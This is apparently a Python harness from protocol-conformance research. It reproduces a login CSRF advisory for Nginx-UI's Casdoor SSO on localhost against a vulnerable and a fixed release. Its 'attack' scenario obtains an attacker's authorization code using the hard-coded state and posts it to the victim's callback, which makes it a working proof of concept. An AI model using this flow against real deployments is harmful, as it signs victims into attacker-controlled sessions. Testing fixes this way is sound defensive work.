"""GHSA-44xr-mrhh-qm78 / CVE-2026-84312, Nginx-UI Casdoor SSO: the OAuth state is hard-coded to the constant
application name and the callback handler never compares it to a per-session value, so the Client proceeds to
the token exchange on a callback that answers no sign-in flow of the user's browser (login CSRF, RFC 6749
s10.12). Affected v2.4.0 (CasdoorCallback calls GetOAuthToken directly), fixed v2.4.1 (GetCasdoorUri stores a
random state in a casdoor_state cookie; CasdoorCallback rejects via validateCasdoorState before GetOAuthToken).

One run per call. Starts the MSC Logger (User-Agent listener P_UA, Client back-channel listener P_BACK),
drives one scenario against nginx-ui (port P_NU) and the case Casdoor (port P_KC), then checks the capture
with the shipped reference-oidc-code-confidential.json.

NOTE: the callback nginx-ui consumes is a POST with a JSON body; the passive Logger parses request bodies only
for application/x-www-form-urlencoded, so T3.code/T3.state are not extracted (they ARE on the wire). The
advisory's requirement here is browser-binding (C22/C23: no token request after a callback that answers no
flow of this browser), which does not depend on the callback body; that is the separating requirement.

Usage: run_nginxui.py <240|241> <conform|attack> <n>    (env RUNA10_SCRATCH, RUNA10_JAR)
conform: the victim (alice) signs in through Casdoor (an authorization request to the AS via the browser),
         then the browser posts the callback to nginx-ui.
attack : the attacker (mallory) obtains a code at Casdoor in his own browser (not through the Logger); the
         victim's browser (which performed NO authorization request) posts the callback to nginx-ui with the
         attacker's code and the constant state. The capture is the victim's browser only.
Writes only tags/claims (events.jsonl) and the checker report under the run directory."""
import html, json, os, re, subprocess, sys, time, urllib.parse, urllib.request, urllib.error

HERE = os.path.dirname(os.path.abspath(__file__))
S = os.environ['RUNA10_SCRATCH']
JAR = os.environ['RUNA10_JAR']
JAVA = os.path.join(subprocess.run(['/usr/libexec/java_home'], capture_output=True, text=True).stdout.strip(), 'bin', 'java')
MODEL = os.path.join('..', '..', 'models', 'reference-oidc-code-confidential.json')
P_UA, P_BACK, P_NU, P_KC = 12410, 12411, 12421, 12420
KC = f'http://localhost:{P_KC}'          # browser-facing Casdoor (ExternalUrl)
NU = f'http://127.0.0.1:{P_NU}'
CID = open(os.path.join(S, 'casdoor', 'clientid.txt')).read().strip()
U = dict(l.strip().split('=', 1) for l in open(os.path.join(S, 'casdoor', 'users.env')) if '=' in l)

rel, scen, n = sys.argv[1], sys.argv[2], sys.argv[3]
RUN = os.path.join(HERE, 'runs', f'nu-{rel}-{scen}-{n}')
os.makedirs(RUN, exist_ok=True)
LOG = open(os.path.join(RUN, 'driver.log'), 'w')


def config():
    ep = [{'actor': 'AS', 'host': f'localhost:{P_KC}', 'path': '/login/oauth/authorize', 'methods': ['GET']},
          {'actor': 'AS', 'host': f'localhost:{P_KC}', 'path': '/api/login', 'methods': ['POST']},
          {'actor': 'AS', 'host': f'host.docker.internal:{P_KC}', 'path': '/api/login/oauth/access_token', 'methods': ['POST']},
          {'actor': 'Client', 'host': f'127.0.0.1:{P_NU}', 'path': '/api/casdoor_callback', 'methods': ['POST']},
          {'actor': 'Client', 'host': f'127.0.0.1:{P_NU}', 'path': '/api/casdoor_uri', 'methods': ['GET']}]
    return {'protocol': 'OIDC', 'sessionId': f'nu-{rel}-{scen}-{n}', 'webapp': '', 'eventLog': 'events.jsonl',
            'keepAnomalous': True, 'defaultSource': 'User-Agent',
            'listeners': {str(P_UA): 'User-Agent', str(P_BACK): 'Client'}, 'endpoints': ep,
            'labels': [
                {'label': 'AuthRequest', 'generic': 'Request', 'path': '/login/oauth/authorize', 'mandatoryParams': ['response_type', 'client_id', 'redirect_uri']},
                {'label': 'TokenRequest', 'generic': 'Request', 'path': '/api/login/oauth/access_token', 'mandatoryParams': ['grant_type', 'code']},
                {'label': 'TokenResponse', 'generic': 'Response', 'path': '/api/login/oauth/access_token', 'mandatoryParams': ['access_token']},
                {'label': 'Callback', 'generic': 'Request', 'path': '/api/casdoor_callback'},
                {'label': 'LoginInit', 'generic': 'Request', 'path': '/api/casdoor_uri'}],
            'metadata': ['response_type', 'client_id', 'redirect_uri', 'scope', 'state', 'nonce', 'code', 'iss',
                         'grant_type', 'access_token', 'id_token', 'token_type', 'expires_in', 'error', 'error_description',
                         'Authorization', 'Cache-Control', 'Pragma']}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


class Browser:
    def __init__(self, through_logger):
        self.jar = {}
        proxy = {'http': f'http://127.0.0.1:{P_UA}'} if through_logger else {}
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler(proxy), NoRedirect)

    def req(self, url, data=None, json_body=None):
        h = {}
        netloc = urllib.parse.urlparse(url).netloc
        ck = self.jar.get(netloc, {})
        if ck:
            h['Cookie'] = '; '.join(f'{k}={v}' for k, v in ck.items())
        body = None
        if json_body is not None:
            body = json.dumps(json_body).encode(); h['Content-Type'] = 'application/json'
        elif data is not None:
            body = urllib.parse.urlencode(data).encode(); h['Content-Type'] = 'application/x-www-form-urlencoded'
        try:
            resp = self.opener.open(urllib.request.Request(url, data=body, headers=h), timeout=30)
            code, headers, text = resp.status, resp.headers, resp.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            code, headers, text = e.code, e.headers, e.read().decode('utf-8', 'replace')
        for sc in headers.get_all('Set-Cookie') or []:
            k, _, v = sc.split(';', 1)[0].partition('=')
            self.jar.setdefault(netloc, {})[k.strip()] = v.strip()
        LOG.write(f'{code} {urllib.parse.urlparse(url).path}\n'); LOG.flush()
        return code, headers, text


def casdoor_session_and_code(browser, user, pw, authorize_url):
    """Establish a Casdoor session for `user`, fetch the authorize page (T1), and obtain the authorization code."""
    q = urllib.parse.parse_qs(urllib.parse.urlparse(authorize_url).query)
    # session
    browser.req(f'{KC}/api/login', json_body={'application': 'nginxui', 'organization': 'msc-rs-runA10',
                                              'username': user, 'password': pw, 'type': 'login'})
    # authorization request to the AS, carried by the browser (T1)
    browser.req(authorize_url)
    # the SPA requests the code (oauth params in the query, as Casdoor expects)
    params = {'clientId': CID, 'responseType': 'code', 'redirectUri': q['redirect_uri'][0],
              'scope': 'read', 'state': q['state'][0]}
    _, _, text = browser.req(f'{KC}/api/login?' + urllib.parse.urlencode(params),
                             json_body={'application': 'nginxui', 'organization': 'msc-rs-runA10', 'type': 'code', 'autoSignin': True})
    return json.loads(text).get('data', ''), q['state'][0]


# Pre-compute the attacker's code directly (not through the Logger).
attacker_code = None
if scen == 'attack':
    att = Browser(False)
    att.req(f'{KC}/api/login', json_body={'application': 'nginxui', 'organization': 'msc-rs-runA10',
                                          'username': U['ATTACKER'], 'password': U['ATTACKER_PW'], 'type': 'login'})
    params = {'clientId': CID, 'responseType': 'code', 'redirectUri': 'http://localhost:12421/', 'scope': 'read', 'state': 'nginxui'}
    _, _, text = att.req(f'{KC}/api/login?' + urllib.parse.urlencode(params),
                         json_body={'application': 'nginxui', 'organization': 'msc-rs-runA10', 'type': 'code', 'autoSignin': True})
    attacker_code = json.loads(text).get('data', '')
    LOG.write(f'attacker code obtained: {bool(attacker_code)}\n'); LOG.flush()


def browser_flow():
    victim = Browser(True)
    if scen == 'conform':
        _, _, uri_text = victim.req(f'{NU}/api/casdoor_uri')     # LoginInit (sets casdoor_state cookie on v2.4.1)
        authorize_url = json.loads(uri_text)['uri']
        code, state = casdoor_session_and_code(victim, U['VICTIM'], U['VICTIM_PW'], authorize_url)
    else:
        code, state = attacker_code, 'nginxui'                   # victim made NO authorization request
    victim.req(f'{NU}/api/casdoor_callback', json_body={'code': code, 'state': state})   # T3 Callback


json.dump(config(), open(os.path.join(RUN, 'config.json'), 'w'), indent=1)
proxy = subprocess.Popen([JAVA, '-cp', JAR, 'eu.fbk.msclogger.StandaloneProxy', 'config.json'], cwd=RUN,
                         stdout=open(os.path.join(RUN, 'proxy.log'), 'w'), stderr=subprocess.STDOUT)
try:
    for _ in range(120):
        if all(subprocess.run(['lsof', '-ti', f'tcp:{p}', '-sTCP:LISTEN'], capture_output=True).stdout.strip() for p in (P_UA, P_BACK)):
            break
        time.sleep(0.25)
    else:
        raise SystemExit('logger did not listen')
    browser_flow()
    time.sleep(1.5)   # let the back-channel token exchange be recorded
finally:
    time.sleep(1)
    proxy.terminate()
    try:
        proxy.wait(timeout=20)
    except subprocess.TimeoutExpired:
        proxy.kill()
    LOG.close()

r = subprocess.run([JAVA, '-cp', JAR, 'eu.fbk.msclogger.conformance.Checker', MODEL, 'events.jsonl', '--json', 'checker-report.json'],
                   cwd=RUN, capture_output=True, text=True)
open(os.path.join(RUN, 'checker.txt'), 'w').write(r.stdout + r.stderr)
